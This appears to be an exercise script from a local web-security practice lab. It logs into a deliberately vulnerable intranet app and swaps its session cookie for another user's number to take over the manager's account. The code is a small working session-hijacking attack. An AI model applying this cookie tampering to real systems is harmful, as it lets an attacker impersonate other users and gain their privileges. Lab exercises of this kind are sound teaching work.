"""D3, part 1: become the manager on the intranet in vulnerable.py. Only this practice app, on your own computer.

You log in with your own account. Then you change the number in your cookie. Which number do you take?
Try it:  py web_lab.py D3 attack
"""
from web_lab import Browser

SESSION_ID = "1002"


def run(browser: Browser) -> None:
    reply = browser.post("/login", name="kim", password="tulip-7")
    print("After logging in, my cookies are", browser.cookies)
    print(reply["text"])
    browser.cookies["session"] = SESSION_ID
    print("With another number in the cookie:")
    print(browser.get("/")["text"])
